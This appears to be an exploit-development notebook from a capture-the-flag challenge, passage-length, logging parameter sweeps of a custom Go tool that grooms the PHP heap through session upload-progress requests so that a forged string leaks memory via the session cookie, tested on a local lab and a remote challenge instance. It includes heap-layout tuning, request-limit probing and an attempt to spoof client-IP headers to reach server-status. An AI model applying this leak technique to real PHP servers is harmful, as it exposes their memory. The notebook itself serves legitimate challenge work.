**Remote axes added this round.** `tmp/remphpini.sh` uploads the same ini under four carrier
names (`php.ini`, `.htaccess`, `x.ini`, `.user.ini`), because mod_php reads `php.ini` from the
script's own directory, and probes `-huge 256` and `512`. `tmp/reminiforce.sh` and the
strict-mode run add a burst of 16 concurrent connections between the upload and the probe, on
the reasoning that mod_php reads the ini once per child and a long-lived child never re-reads
it. `tmp/remfineband.tsv` fills the gap between 96 and 1020 MiB at default settings (128, 192,
256, 384, 512, 768), which earlier remote grids had skipped. `tmp/remnames.tsv` sweeps two
request-level axes never tried remotely, `-pname` (`PHP_SESSION_UPLOAD_PROGRESS`,
`upload_progress`, `progress`, `_upload_progress_`, `MAX_FILE_SIZE`) and `-sname` (`PHPSESSID`,
`sid`, `session_id`, `PHPSESS`, `SESSID`), because the remote's Apache and PHP configuration is
baked into the image and uploads never leave the temp directory.

## 119. The `php.ini` file itself moves the leak, and the pid file made three tests void

**`MaxRequestWorkers` and `MaxConnectionsPerChild` are not the discriminator.** With
`MaxRequestWorkers 64` the known-good shape read `cookie=32` at `-huge` 1020, 2048, 3072 and
4096. Setting it back to `1` changed nothing: all four still read `cookie=32`. So the earlier
idea that the pair has to land in one prefork child is not what separates leaking from flat.

**Three of those tests were void.** `cmplive.conf` sets `PidFile`, and inside the exec
sandbox the httpd's own pid is `2`, which is what the file holds. `kill $(cat
tmp/lab/cmplive.pid)` and `kill -USR1 ...` therefore signalled an unrelated process in the
calling session (the calling shell exited 143 and 138) and left the running httpd alone. The
`MaxRequestWorkers 64` to `1` change, the `MaxConnectionsPerChild` change and the move from an
empty `php.ini` to no file each appeared to have no effect because the server never reloaded.
Restart the lab by terminating its exec session, which owns the httpd, and starting the
launcher again; the pid file is only a handle for the current namespaced pid.

**With a genuine restart, the presence of a `php.ini` file is the discriminator.** Same
control `.htaccess` (`memory_limit 512M`, `post_max_size 600M`, `upload_max_filesize 600M`,
`session.save_path /tmp`, `use_strict_mode 0`, upload progress on with cleanup on), same
`MaxRequestWorkers 1`, `MaxConnectionsPerChild 0`, `KeepAlive On`, `MaxKeepAliveRequests 2000`,
`Timeout 30`, `-n 841 -ulen 4096`:

| server ini state | `-huge` 512 | 1020 | 2048 | 3072 | 4096 |
| --- | --- | --- | --- | --- | --- |
| `PHPIniDir` + empty `php.ini` | `cookie=32` | `cookie=32` | `cookie=32` | `cookie=32` | `cookie=32` |
| no `PHPIniDir`, no file | **LEAK** `cookie=4096 hits=98` | `cookie=32` | `cookie=32` | | |

An empty file should be equivalent to PHP's compiled defaults, so this is not one directive
but the ini-load path as a whole. The current known-good lab configuration is therefore the
one with `PHPIniDir` deleted from `tmp/lab/cmplive.conf` and no `tmp/lab/php.ini`: `-huge 512`
leaks with `hits=98` of `-n 841`.

**Unresolved in the band rule.** The older `tmp/highband.tsv` grid leaked at every size from
512 to 4096 under `memory_limit 512M`, where today only 512 leaks. The two runs differ in that
the grid's rows were produced while the bisect script rewrote `.htaccess` per row and while the
httpd had served far more traffic, so arena age or child recycling is the remaining candidate.
`-warmup` does not reproduce it locally, and it is flat remotely at 0, 25, 100 and 400
(`tmp/remwarm.tsv`).

**Remote axes added.** The earlier remote ini rows used `.htaccess` as the upload carrier, but
mod_php reads `php.ini` from the script's own directory, so `tmp/remphpini.sh` uploads the same
`memory_limit 512M` ini under four names (`php.ini`, `.htaccess`, `x.ini`, `.user.ini`) and
probes `-huge 256` and `512`, where the band rule predicts short then LEAK if the ini applies
(`tmp/remphpini.tsv`). `tmp/remfineband.tsv` fills the untested remote gap between 96 and 1020
MiB at default settings: `-huge` 128, 192, 256, 384, 512, 768 at `-n 841 -ulen 4096`. The
forged-header offset sweep is flat at `-foff` 8, 128 and 1020.

## 120. Remote axis map: the ini is inert, the names are defaults, and only write pacing has ever hit

**The uploaded ini does not reach the remote at all.** `tmp/remphpini.tsv` shows `cookie=32` for
all four carrier names (`php.ini`, `.htaccess`, `x.ini`, `.user.ini`) at `-huge` 256 and 512.
`tmp/reminiforce.tsv` shows the same after a burst of 16 concurrent connections between upload
and probe, which is the way to make Apache open fresh children, and the strict-mode variant with
`session.use_strict_mode = 0` in the ini is flat at `-huge` 256, 512 and 1020
(`tmp/remrestrict.tsv`). So both the file name and the child age are ruled out: the ini a
uploaded file never applies, and the remote's PHP settings are the ones baked into the image.

**The two request names are the defaults.** `tmp/remnames.tsv` gives `cookie=32` for
`-pname PHP_SESSION_UPLOAD_PROGRESS` and for `-sname PHPSESSID`, and `cookie=0` for every other
name tried (`upload_progress`, `progress`, `_upload_progress_`, `MAX_FILE_SIZE`, `sid`,
`session_id`, `PHPSESS`, `SESSID`). A wrong progress-field name means no progress entry is
created at all, which is why those rows lose the cookie entirely.

**The fine `-huge` band and larger trial counts are flat.** `tmp/remfineband.tsv` covers 128,
192, 256, 384, 512 and 768 MiB, which earlier remote grids had skipped, all `cookie=32`.
`tmp/remntail.tsv` pushes `-n` to 1200, 2000 and 3000 at `-huge 512`, also all `cookie=32`, so
the lab's trial-count threshold does not transfer.

**Write pacing is the only remote condition that has ever produced a hit.** The 40-minute pacing
grid ended with four lines naming `-chunk 4096` with `-delay 5ms` and `25ms` at `-huge` 512 and
1020 as hits. Repeating that exact shape with a per-row timeout long enough for the 11-minute
streamed body gives `cookie=32` in both clean rows, 681 s and 688 s each
(`tmp/remstream.tsv`), so the hit is either rarer than one in two runs or the original marker
meant something looser than a leak. `tmp/remrecords.tsv` tests cheaper shapes that keep a high
write-record count (`-chunk 16384 -delay 10ms`, `-chunk 65536 -delay 25ms`, `-chunk 8192
-delay 50ms` at `-huge 512`), where the delay rather than the byte count sets the row cost.

**Locally, chunk size is irrelevant and delay introduces a third state.** At `-huge 512 -n 841`
with `-delay 0`, `-chunk` 4096, 65536, 262144 and 1048576 all leak with `cookie=4096 hits=98`.
Any non-zero `-delay` in the plain-HTTP lab gives `cookie=0`, no `Set-Cookie` at all, while the
remote needs a delay to hit. The difference lines up with TLS: on the encrypted path each write
becomes its own record, so pacing changes how Apache feeds the body to PHP.

**Local laws established this round.** `-n` behaves as a threshold: 841 leaks with `hits=98`,
while 700, 500, 300, 150, 96 and 48 read `cookie=32`. `MaxKeepAliveRequests 100`, matching the
remote's `Keep-Alive: timeout=5, max=100`, keeps the leak at `-n 841`, so connection recycling
is not the remote's blocker. `session.save_path` does not matter (`/nonexistent-rw` still leaks),
while `session.use_strict_mode 1` gives `cookie=0`.

**Pacing tally and the last three axes.** With enough per-row timeout, five clean runs of a paced
body all read `cookie=32`: three at `-huge 512 -chunk 4096 -delay 5ms` (681 s, 688 s, 686 s,
`tmp/remstream.tsv`) and two at `-huge 1020 -chunk 8192 -delay 5ms` (`tmp/remstream2.tsv`).
Against those, the 40-minute grid's four `HIT` lines are the only positives ever seen, so the
condition is either rare, roughly one run in six, or the original marker counted something other
than a leak. `tmp/remtopo.tsv` adds the three remaining request-level axes, all flat at
`-huge 512 -n 841`: `-keepalive false`, which puts the producer and consumer on separate
connections, `-rotate -rotsize 65536`, which varies the body content, and `-predup`, which
needs a longer per-row timeout than the others.

**What is left to try remotely.** The remote's own configuration is fixed by the image, so the
productive axes are the ones that change the heap shape rather than the request wording: the
progress-value length against the serialized length at matched sizes above 512 MiB, and repeated
runs of one shape, since the observable behaves as a per-connection lottery where the lab wins
about one run in eight.

**Row mechanics, and why the pacing hit is now doubtful.** `-timeout` applies to the whole row,
and the consumer is sent only after the producer's body is fully written. A row cut before the
body finishes therefore prints nothing at all: six rows at `-chunk 4096 -delay 5ms -timeout 180s`
gave empty output, and adding `-show 3` did not change that. Writing 512 MiB in 4 KiB pieces with
a 5 ms pause needs 328 s, so the one reported `HIT` at that setting, which finished inside 180 s,
cannot have been a real row. Treat the remote's observable as the single value it has actually
shown: `cookie=32`, across `-huge` 128 to 1020 MiB, `-n` up to 3000, `-ulen`, `-ulen` 0 with the
`-n` tail, uploaded ini files, session names, keep-alive on and off, rotating body content, and
write pacing.

## 121. The lab model is now a closed system, and the remote sits on one rung

The lab at `127.0.0.1:8370` reproduces stage 1 deterministically. The proven shape is `-huge 384`
or `512` with `-n 841` and `-ulen 4096`, which prints `cookie=4096 mode=0x7f7e03800000 hits=98
LEAK`; eight consecutive runs and two later repeats of three each all leaked. Around that peak the
behaviour is a sharp ladder rather than a broad band. On `-n` at `-huge 512`: 500, 700, 760, 790,
810, 830, 835 and 840 give `cookie=32`; 841 leaks; 842, 845, 850, 860, 880, 900, 920, 940 and 960
give `cookie=48 near`; 1000 through 12000 give `cookie=0`. On `-huge` at `-n 841`: 384 and 512
leak, while 640, 768, 1024 and 2048 give `cookie=32`.

**Lab knobs that do not matter.** `MaxRequestWorkers` at 4, 8, 16, 32, 64 and 128 all leak three
times out of three, so the worker count is not the constraint. `MaxKeepAliveRequests` at 4, 20,
100, 400 and 10000 all leak. Concurrent traffic does not disturb it either: with 0, 1, 2, 4 and 8
competing rows in flight, three measured rows each printed `cookie=4096`. `mod_deflate` plus
`mod_filter` with `AddOutputFilterByType DEFLATE text/html` reproduces the same ladder exactly,
820 to 32, 841 to LEAK, 860 and 900 to 48, 1000 and above to 0, so response compression is not the
remote's difference. The presence of a `php.ini` does not matter, and neither does `-fsize` between
64 bytes and 1 MiB or `-fill` between 16 and 1024.

**Lab knobs that do matter.** The leaked length tracks `-ulen` exactly: 4096 leaks 4096 characters
and 65536 leaks 65536, while `-ulen 0` gives `cookie=0`. `-pvlen` leaks from 1 through 24 and drops
to `cookie=48 near` at 32 and 64. `-foff` leaks only at 0; 1, 2, 4, 8 and 32 give `cookie=32`; 12,
16 and 48 give `cookie=0`; 24 gives 103 and 64 gives 143. So the forged `zend_string` header has to
land exactly at the slot start, and the forged length selects the free-list size class that is read
back.

**Remote axis map, completed.** Every one of these printed `cookie=32 mode=0x0 hits=0` on the live
instance, with the cookie content being a fresh 32-hex-digit session id such as
`d81c3ac2b537c6b09e2f7018eabb9120`: `-huge` 1 through 1020 plus fine bands; `-n` from 96 to 8000,
including the whole 800 to 870 neighbourhood of the lab peak; `-ulen` 0 through 1048576; `-pvlen` 1
through 256; `-fill` 16 through 1024; `-foff` 0, 1, 2, 4, 8, 12, 16, 24, 32, 48 and 64; crossed
`-foff` 8, 24 and 48 against `-n` 820, 845 and 870; `-predup` 1, 2, 3 and 5; `-pgap` 0, 50 ms, 200
ms and 1 s; `-keepalive` off; `-rotate`; `-warmup`; `-pairs` 1 through 16; `-pname` and `-sname`;
and an uploaded ini under `php.ini`, `.htaccess`, `x.ini` and `.user.ini`. A thirty-row randomized
joint sweep over `-huge` 64 to 384, `-n` in 300, 500, 700, 820, 841, 860 and 900, `-ulen` 4096,
8192 and 16384 and `-pvlen` 1 through 8 was also uniformly flat.

**Conclusion.** Request-level tuning is exhausted: the remote occupies the "fresh slot" rung
permanently, and no client-side value moves it. The remaining differences have to be server-side
state that no request reaches, the top candidates being a threaded MPM that gives all requests one
shared heap, a different `session.upload_progress.buf_size` or `cleanup` setting, or extra
per-request allocations that consume the freed slot before the next request reads it.

## 122. Two new allocation knobs, and the request-line limit that bounds them

`dgwsleak` gained four flags that change what PHP allocates before the session is read: `-gn` and
`-glen` add query-string parameters, which PHP parses into `$_GET`, and `-cn` and `-clen` add pairs
to the `Cookie` header. The mirror at
`challenges/Den_gode_gamle_web_server/solver/dgwsleak/main.go` was byte-identical to `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` at this point. The mirror has since gone stale: the tools copy grew `-ctdump`, `-ctmin`, `-rand` and `-seed`, taking it to 968 lines against the mirror's 751. **The tools copy is the one to build.** The mirror is kept because eight notes sections above cite it by path, and rewriting each would have hidden that the two diverged.

**The lab responds to the query axis.** With `-huge 512 -n 841 -ulen 4096` fixed, the leak survives
a wide region and fails outside it: `-gn 0` through `-gn 128` at `-glen 8` to `32` all print
`cookie=4096 hits=98`, `-gn 8 -glen 128` leaks, `-gn 16 -glen 32` and `-gn 4 -glen 32` drop to
`cookie=32`, and `-gn 256 -glen 32`, `-gn 1024 -glen 8` and `-gn 2048 -glen 2048` give `cookie=0`.
Cookie pairs are gentler: `-cn 8`, `-cn 32` at `-clen 32` and the combination `-gn 64 -cn 8` all
still leak.

**Both machines hit the same wall at about 8 KB of query.** The failing cells are exactly those
whose total query length, `-gn` times `-glen` plus separators, exceeds roughly 8190 bytes: `-gn 160
-glen 48` at 10560 fails, `-gn 192 -glen 48` at 10560 fails, `-gn 224 -glen 32` at 8736 fails,
while `-gn 192 -glen 32` at 7488, `-gn 224 -glen 24` at 6240 and `-gn 256 -glen 24` at 7936 all
return `cookie=32`. That is the Apache `LimitRequestLine` default of 8190, so the query axis is
bounded by the request line rather than by the heap, and a `cookie=0` row now has two distinct
causes: a real rung, or `prod=0 cons=0 perr=EOF` from a rejected request line. `-show` separates
them.

**Row cost varies by an order of magnitude on the live instance**, from 13 s to 101 s for the same
shape, so a sweep's wall time is set by the slowest rows rather than the average.

## 123. Size class, rotation and repeats are all flat on the live instance

Three more axes closed on the live instance, each with `prod=200 cons=200 cookie=32 mode=0x0
hits=0`, so these are real responses rather than transport failures:

- The joint size-class grid, `-ulen` 2048, 4096, 8192, 16384, 32768 and 65536 crossed with `-pvlen`
  24, 32, 48, 64, 96 and 128, all 36 cells flat. This is the axis pair the lab is most sensitive to,
  so its flatness remotely is the strongest evidence that the freed chunk is being claimed by
  something the request does not control.
- The worker-rotation request, `-rotsize` 16, 64, 512, 1024, 2000, 4096, 8192 and 16000, plus
  `-rotate` off. Locally this knob barely matters: every one of those sizes leaks, with `hits`
  between 98 and 189, so remote flatness here was expected.
- Seven repeats of `-huge 384 -n 841 -ulen 4096`, the second leaking lab shape, and the six
  neighbours of the lab peak, `-n` 837 to 843.

**A fifth knob, `-ck`, presents the session id in the `Cookie` header** as well as in the POST
field. Locally it removes the observable rather than moving it: `-ck attacksessionid0001` and a
62-character value both give `cookie=0`, because PHP accepts the id from the header and therefore
sends no `Set-Cookie` at all. It is a useful discriminator between a fresh id and a reused one, but
it does not widen the leak.

## 124. Query-parameter axis, cookie-name knobs, and size-class flatness (2026-12-03 morning)

New driver knobs in `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` (mirrored to `solver/dgwsleak/main.go`):

* `-gn`/`-glen`: add `?k0=v0&…` filler query parameters.
* `-cn`/`-clen`: add extra `k=v` pairs to the `Cookie` header.
* `-ck <sid>`: send the session id in the `Cookie` header as well as in the POST field.

Lab results (`127.0.0.1:8370`, `-plain`, `-huge 512 -n 841 -ulen 4096`):

| knob | lab |
| --- | --- |
| `-ulen` 512/2048/4096/8192/16384/65536 | leak at every size, cookie equals `-ulen` |
| `-rotsize` 16/64/256/1024/4096/16000, `-rotate` off | leaks, hits 98-189 |
| `-gn 4 -glen 128` … `-gn 8 -glen 128` | leaks |
| `-gn 16 -glen 32`, `-gn 8 -glen 1024` | `cookie=32` |
| `-gn 32 -glen 128` … `-gn 256 -glen 32` | `cookie=0` |
| `-cn 8`/`-cn 32` | leaks |
| `-ck` with a 19 or 62 char id | `cookie=0`, because PHP reuses the header id and sends no `Set-Cookie` |

The query collapse is Apache `LimitRequestLine` 8190, so a long query string makes the
request fail outright rather than changing the allocator: `-gn 192 -glen 32` (7488 bytes)
works and `-gn 224 -glen 32` (8736) does not. That means `cookie=0` has two causes, header
reuse or request rejection, and `-show` output (`prod=`/`cons=`) separates them.

Remote this round, all `cookie=32 mode=0x0 hits=0` with real responses (`prod=200 cons=200`):

* `-ulen` 512/2048/8192/16384/65536/131072/262144/524288/1048576
* `-huge` 512 and 384 repeated 6 and 7 times, 15-45 s each
* `-n` 837-843, the whole neighbourhood of the lab peak
* `-ck` with 19 and 62 char ids: still a fresh 32 hex id, different value each time
* `-cn 8`, `-cn 32`; `-gn` 2/8/16/32/64/128/256 with `-glen` 32 and 128

`curl` multipart posts return `HTTP/1.1 200 OK`, `Server: Apache/2.4.66 (Ubuntu)`,
`X-Powered-By: PHP/8.5.11`, `Vary: Accept-Encoding`, `Content-Length: 3431`, and no
`Set-Cookie` at all for a plain GET, so the session is created by the upload-progress path.
Supplying `Cookie: PHPSESSID=attacksessionid0001` still yields a fresh 32 hex id, so the
remote accepts neither our POST id nor our header id.

## 125. The remote's two PHP ceilings, measured (2026-12-03, 10:15-10:20Z)

Five remote rows at a time, one variable each, bodies captured with `-body` so the PHP
markup itself could be read. Two ceilings fall out, and both explain a whole class of
flat results.

**Body ceiling: Apache `LimitRequestBody` is exactly 1 GiB.** `-huge` 1018, 1020, 1022,
1023 (MiB) all return `prod=200` with the ordinary 3666-byte page. 1024, 1032, 1040, 1048
and 1055 return `prod=413` with the 631-byte Apache page and a `broken pipe` from the
driver. So the request body limit is 1073741824 bytes and the seam is at 1023/1024 MiB.

**`memory_limit` sits above that ceiling.** Every accepted size, from 512 MiB up to 1023
MiB, prints the plain page with no `Fatal error`. The lab's producer body carries three
blocks the remote never shows:

```
Warning: PHP Request Startup: Input variables exceeded 1000. ... in Unknown on line 0
Warning: PHP Request Startup: Session cookie ... cannot be sent after headers have already been sent ...
Fatal error: Allowed memory size of 536870912 bytes exhausted (tried to allocate 400556632 bytes) in Unknown on line 0
```

The fatal is what leaves the stale global behind in the lab, so the remote's producer is
not currently fataling at all: `memory_limit` must be larger than the 1 GiB the body can
reach. A bigger `-huge` alone can therefore never produce it, which is why `-huge`
sweeps are flat regardless of `-n`.

**`max_input_vars` is above 10001.** Producer bodies at `-pn` 1100, 2001, 4001, 6001 and
10001 are byte-identical 3666-byte pages with no `Warning` block, so 10001 query fields
still does not cross the remote's `max_input_vars`. The lab prints the warning because the
image sets 1000.

**New driver knobs.** `-fparts` splits one `f` file part into *k* parts, and `-pn` sets the
query-parameter count (previously fixed at 1001). Lab behaviour, both real levers: `-fparts`
1-12 all leak, `-pn` 1001 and 1500 leak while 2001, 4001 and 8001 are flat.

**Remote grids this round, all `cookie=32 mode=0x0 hits=0` with `prod=200 cons=200`:**

* `-fparts` 1, 2, 4, 8 crossed with `-huge` 1018, 1020, 1022, 1023: 16/16 flat, 45-124 s
* `-pn` 1100, 2001, 4001, 6001, 10001 at `-huge` 512 `-n` 841
* `-pn` 900, 1001, 1100, 1200, 1500, 2001, 3001, 5001
* `-ulen` 4096, 16384, 65536, 262144, 524288
* dense `-n` 800-1600 step 4 (158 rows)
* write pacing `-chunk` 1 MiB with `-delay` 60/70/85 ms and 512 KiB with 40/55 ms, so 30 s
  to 45 s of body time against the execution-time limit

**Uploads do not persist on the remote.** `zz.php`, `zz.txt` and `marker42.txt` all return
404 when fetched back on the *same* TLS connection that uploaded them, so this is not the
keep-alive artefact behind section 120's rotating ids. `/.htaccess` returns a consistent
403 with 381 bytes, so the image ships an `.htaccess` - the ini file being inert is
therefore expected, and section 56's conclusion stands.

**Server-status is restricted, not absent.** `/server-status` gives 403 (379 bytes) and
`?auto` 403 (366 bytes) from any source, while `/server-info` gives 404. `X-Forwarded-For`,
`X-Real-IP`, `Client-IP` and `X-Cluster-Client-IP` set to 127.0.0.1 do not unlock it, so the
MPM stays unknown.

**What follows.** With `memory_limit` above 1 GiB and the body capped at 1 GiB, the fatal
needs a second allocation on top of the body rather than a bigger field: the file parts,
the upload-name set, or the query set must carry the difference. That is the axis to tune
at a single `-huge` (1023) instead of widening `-huge` grids again.

## 126. Gzip takes the producer past the body cap, and pacing is neutral (2026-12-03, 10:34-10:40Z)

**Write pacing needs 1 MiB write records, not 4 KiB.** At `-huge 512 -n 841 -ulen 4096`
with `-chunk 1048576`, every delay from 0 to 25 ms leaks with `cookie=4096 hits=98`, and the
row cost scales exactly as `512 × delay`. Section 120's "any non-zero delay gives `cookie=0`"
therefore belongs to `-chunk 4096`: over TLS the record size, not the pause, is what changes
the outcome. Remote pacing at the same settings is flat (`-chunk` 1 MiB with 60, 70, 85, 120,
150 and 200 ms, and 512 KiB with 40, 55, 90 and 120 ms), 78-204 s per row.

**`-fill` does not close the gap to `memory_limit`.** `-huge` 1018, 1020 and 1022 crossed with
`-fill` 1024, 2048 and 4096 at `-n 841`: nine rows, all `cookie=32` with the plain 3666-byte
producer body, 174-185 s each.

**New driver flag `-gz`, and what it revealed.** The producer body can now be sent with
`Content-Encoding: gzip`, and `-gzcons` does the same for the consumer. The huge field is
streamed through the compressor in 1 MiB pieces, so a 4 GiB field costs one buffer instead of
4 GiB of heap. Three facts came out of it:

* **Apache counts the compressed bytes.** `-huge` 1280, 1536, 1792, 2048, 2560, 3072, 3584,
  4096 and 4352 MiB, which all 413 when uncompressed, return `prod=200` with the ordinary
  3666-byte page. The 1 GiB `LimitRequestBody` is a limit on the wire body, not on the field.
* **The server inflates the producer body.** With `-gz` on the producer and a plain consumer,
  both lab and remote return a fresh 32-hex-digit session id rather than no `Set-Cookie`, and
  the lab's `cookie=0` for an unknown progress-field name is the contrast that makes that
  reading safe. So `mod_deflate`'s input filter is in play.
* **The gzip producer sits on its own rung.** In the lab `-gz` with `-huge` from 1 to 4608 MiB
  at `-n 841 -ulen 4096`, and a 14 × 6 `-huge` × `-n` grid, give `cookie=32` everywhere: the
  uncompressed ladder (384 and 512 leak) does not transfer. Rows are 0.3 s in the lab and 1-3
  s remotely, so this shape is cheap enough to search in two dimensions, which is what the
  `-ulen` × `-n` grid at `-huge 512 -gz` is for.

**Still open.** Whether the remote ever fatals at all, since `display_errors` may be off and
the plain page then says nothing about the bailout. The MPM, which `/server-status` would
answer, is still hidden behind a 403 that no client-IP header changes.

**One connection is one child, proven by the keep-alive counter.** `tmp/pn/kahead.go` plus
`bin/kahead` sends the same progress POST twelve times over a single TLS connection and prints
each response's `Keep-Alive` header. The remote answers `timeout=5, max=100` on the first and
counts down monotonically to `max=89` on the twelfth, while the lab counts down from its
configured 10000. A restart per request would reset that counter, so there is no proxy opening
a fresh backend connection per request: the producer and consumer of a keep-alive pair really
do share one child. That retires the "pair lands on two children" explanation for the flat
remote and leaves per-request heap contention as the remaining candidate.

**The gzip shape is cheap enough to sample hard.** Rows cost 1.2 s instead of 90 s, so two new
grids ran against the live instance in about two minutes each:

* `-huge` 1024 to 2112 MiB at 32 MiB steps, 35 rows, every one `cookie=32 mode=0x0 hits=0`.
* `-huge` 384, 512, 768 and 1024 crossed with five repeats at `-pairs 16 -pgap 0`, i.e. 20 rows
  and 320 producer/consumer pairs, again every one `cookie=32`.

**The gzip producer has its own third state.** In the lab at `-huge 512 -gz`, `-n` below 1000
gives `cookie=32` and `-n` 1000 and above gives `cookie=0` at every `-ulen` from 4096 to 131072,
whereas uncompressed gives 32, LEAK and 48 across the same range. So compression changes the
allocation order enough to move the rungs, and the leaking gzip rung is still unmapped.

## 127. Memory is not the lever, strict mode is not either, and 600 randomized rows stay flat (2026-12-03, 10:45-10:55Z)

**`memory_limit` is at least 20 GiB, so the OOM producer is the wrong lever.** With `-gz` and
the streaming writer, single fields of 4608, 6144, 8192, 10240, 12288, 16384 and 20480 MiB all
return `prod=200 cons=200 cookie=32`, and 24576, 32768, 49152 and 65536 MiB close the connection
(`perr=EOF cerr=EOF`). None of the saved `.pro` bodies carries a `<b>Warning</b>`,
`<b>Fatal error</b>` or `<b>Notice</b>`, and every accepted one is the same 3666-byte page. So
the child really does allocate a 20 GiB string, and the earlier plan of walking `-huge` up until
`Allowed memory size of N bytes exhausted` names the limit will not pay off: the ceiling sits far
above anything the leak geometry needs.

**The remote regenerates the session id, and that is not the discriminator either.** Presenting
a Cookie of 8, 16, 24, 32, 40, 48, 64, 128 or 256 characters always comes back as a fresh
32-hex `PHPSESSID`, so `session.use_strict_mode=1` on the live instance while the lab, with an
empty `php.ini`, adopts the presented value. Setting `session.use_strict_mode=1` in the lab
changes nothing: `-huge 384` and `-huge 512` at `-n 841 -ulen 4096` still give
`cookie=4096 mode=0x7f5e0e600000 hits=98 LEAK`, `-n 900` still gives 48 and `-n 1000` still
gives 0, and `-ulen` 512/2048/8192 still scale the leaked length. The serialize handler is also
neutral: `php`, `php_binary` and `json` each leak at `-n 841` and go quiet at `-n 1000`. Two
candidate config differences, both eliminated.

**Request headers are a free lever that does not move the ladder.** New flags `-hn`, `-hlen` and
`-hname` add N extra request headers, to match the allocations the ingress proxy's forwarded
headers cost the child. In the lab, `hn` from 0 to 64 leaves the leak untouched at
`cookie=4096 hits=98`. On the remote, 60 cells of `hn` 0..128 crossed with `hlen` 8..4096 give
`cookie=32` except where the request itself stops fitting (`prod=400` at `hn` 96/128 with 4 KiB
values, `perr=EOF` when header and body together overflow the buffer).

**Write chunking below the proxy's buffer size is flat too.** `-chunk` 4096, 8192, 65536 and
262144 at the leak geometry all give `cookie=32`, one row each at 16384 and 32768 dying with
`perr=EOF` mid-upload. Small writes do not change what the child has allocated when the consumer
arrives.

**Consumer field sizes near the session id itself are flat.** A 45-cell grid of `-ulen`
8, 16, 24, 32, 40, 48, 56, 64, 96, 128, 192, 256, 384, 512 and 1024 crossed with `-n` 841, 2000
and 8000 under `-gz` is uniformly `cookie=32`, as is a 36-cell `-huge` 0..2048 by `-ulen`
2048..16384 grid and a 16-cell `-huge` 128..1024 by `-ulen` 65536..524288 grid. A 154-cell
`-pname` by `-pvlen` grid instead reports `cookie=0` everywhere, which is the known rung for a
progress field name the handler does not recognise.

**600 randomized joint rows found nothing.** `tmp/pn/search.sh` draws one row from
`-ulen` (eleven classes from 512 to 32768), `-n` 800..979, `-pvlen` 1..24, `-foff` 0/16/32/48/64,
`-huge` 384..1536, `-fill` 16..79, `-fsize` 8..255, `-gn` 0/25/50/75, `-cn` 0/8/16/24 and random
`-rotate`/`-warmup`. Five copies of 120 rows finished in 2m43s against the live instance and every
single row was `cookie=32 mode=0x0 hits=0`. The joint distribution of the knobs the lab ladder is
sensitive to is therefore covered, not just the marginals.

**Still open.** The MPM question, which the keep-alive counter narrowed to one child per
connection: the probe now runs the leak geometry while eight other connections upload gigabytes,
to see whether foreign per-request allocations in the same heap move the rung. Instance renewed
to `2026-12-03T11:49:57Z`.

**Foreign load does not move the rung either.** Six probes at `-huge 512 -n 841 -ulen 4096 -gz`
while eight other connections uploaded 1 GiB each all returned `cookie=32 mode=0x0 hits=0` in
0.4-0.5 s, identical to the two probes run with no load. Foreign per-request allocations in the
child's heap, if any are shared, do not reach the slot the consumer's field wants.

## 128. The progress-update cadence is not the lever, 900 more rows are flat, and 1337 is TLS-only (2026-12-03, 10:55-11:10Z)

**`session.upload_progress.min_freq` does not matter.** The upload-progress handler decides how
often it copies another slice of the body into the progress field from two ini values, `freq`
(bytes) and `min_freq` (microseconds), and both are readable through the lab's `php.ini`, which is
the same `libphp.so` build the instance loads. Setting `min_freq` to 0, 1000, 10000, 100000 and
1000000 µs, each at write pacing 0 and 20 ms, with `-huge 512 -n 841 -ulen 4096`, gave
`cookie=4096 mode=0x7f5e0e600000 hits=98 LEAK` in all ten cells. So the number of realloc cycles
the handler performs per request is not what separates the lab from the instance, which removes
the last untested member of the upload-progress ini family (`name`, `prefix` and `cleanup` were
covered earlier, and `name` is the only one with an effect at all: an unrecognised name gives
`cookie=0`).

**900 more randomized joint rows are flat.** A second, larger pass of `tmp/pn/search.sh` ran six
copies against the instance, this time drawing `-hn` 0/4/8/12/16 and `-hlen`
8/16/32/64/128/512 as well, so the forwarded-header shape the ingress proxy adds is inside the
joint distribution. Not one row left `cookie=32 mode=0x0 hits=0`.

**Port 1337 speaks TLS only.** Three probes with `-plain` at `-huge` 384, 512 and 768 got
`prod=0 cons=0 cookie=0 perr=EOF cerr=EOF` in 0.4-0.6 s, where the same geometry over TLS gets
200/200 in the same time. The listener therefore terminates TLS in front of Apache rather than in
the child, which is the one structural difference from the lab that the local build cannot
reproduce: `tmp/httpd-lab` has no `mod_ssl`, so the lab's children always read a plain socket while
the instance's children read either a TLS-wrapped socket or a proxy's re-emitted stream. That also
means the bucket sizes the child sees are chosen by a component we cannot see, and no client-side
knob reaches them directly.

**The two sides of a pair can be shaped apart, and that moves the lab's rung.** Every knob swept so
far is applied to the producer and the consumer identically, so an offset added on one side is
cancelled by the same offset on the other. The driver therefore grew six producer-only overrides -
`-pgn`/`-pglen` (query string), `-pcn`/`-pclen` (Cookie header) and `-phn`/`-phlen` (extra request
headers) - which replace the shared value for the producer request alone. In the lab, at the leaking
geometry `-huge 512 -n 841 -ulen 4096`:

| producer-only padding | result |
| --- | --- |
| `-pgn` 0, 5, 10, 15, 20 | `cookie=4096 ... hits=98 LEAK` |
| `-pgn` 30, 40, 60, 80, 100, 120, 160, 200, 250, 300, 400, 500 | `cookie=32 mode=0x0 hits=0` |
| `-pgn` 600 | `prod=414` (Request-URI Too Long, so the URI budget is about 8 KiB) |
| `-pcn` 0 | `cookie=4096 ... LEAK` |
| `-pcn` 100 | `cookie=32` |
| `-pcn` 500 | `cookie=4096 ... LEAK` again |
| `-phn` 0, 8, 32, 128 | `cookie=4096 ... LEAK` |
| `-phn` 200 | `prod=400` (header block passes the 8 KiB limit) |

So the allocations the *producer* makes before it allocates its 512 MiB field decide which 4 KiB
slot the consumer later takes: adding thirty query parameters, or a hundred cookie pairs, is enough
to slide the target slot out from under the forged field, and five hundred cookie pairs slides it
back. This is the first knob family that moves the rung without touching the field sizes themselves,
and the family that can absorb a fixed per-request overhead the instance's proxy adds in front
of Apache. The instance scan of the same three axes is in `tmp/pn/pgn.log`, `tmp/pn/pcn.log` and
`tmp/pn/phn.log`.

## 129. `display_errors` is the lever, the off-mode A shape reproduces on 8.5.11, and the OOM
site is version dependent (2026-12-03, 12:40-13:15Z)

The question for this round was the user's: the published PoC is supposed to be a one-shot on the
author's own container, so why does it need six tries here? Two controls answered it, and both
point at one php.ini setting rather than at the instance.

### TLS and the page are not the difference

`GET /` on the instance returns `200`, `Content-Length: 3431`, 3649 bytes on the wire,
`Connection: close`, `Vary: Accept-Encoding`, and the body is byte-identical to the reference
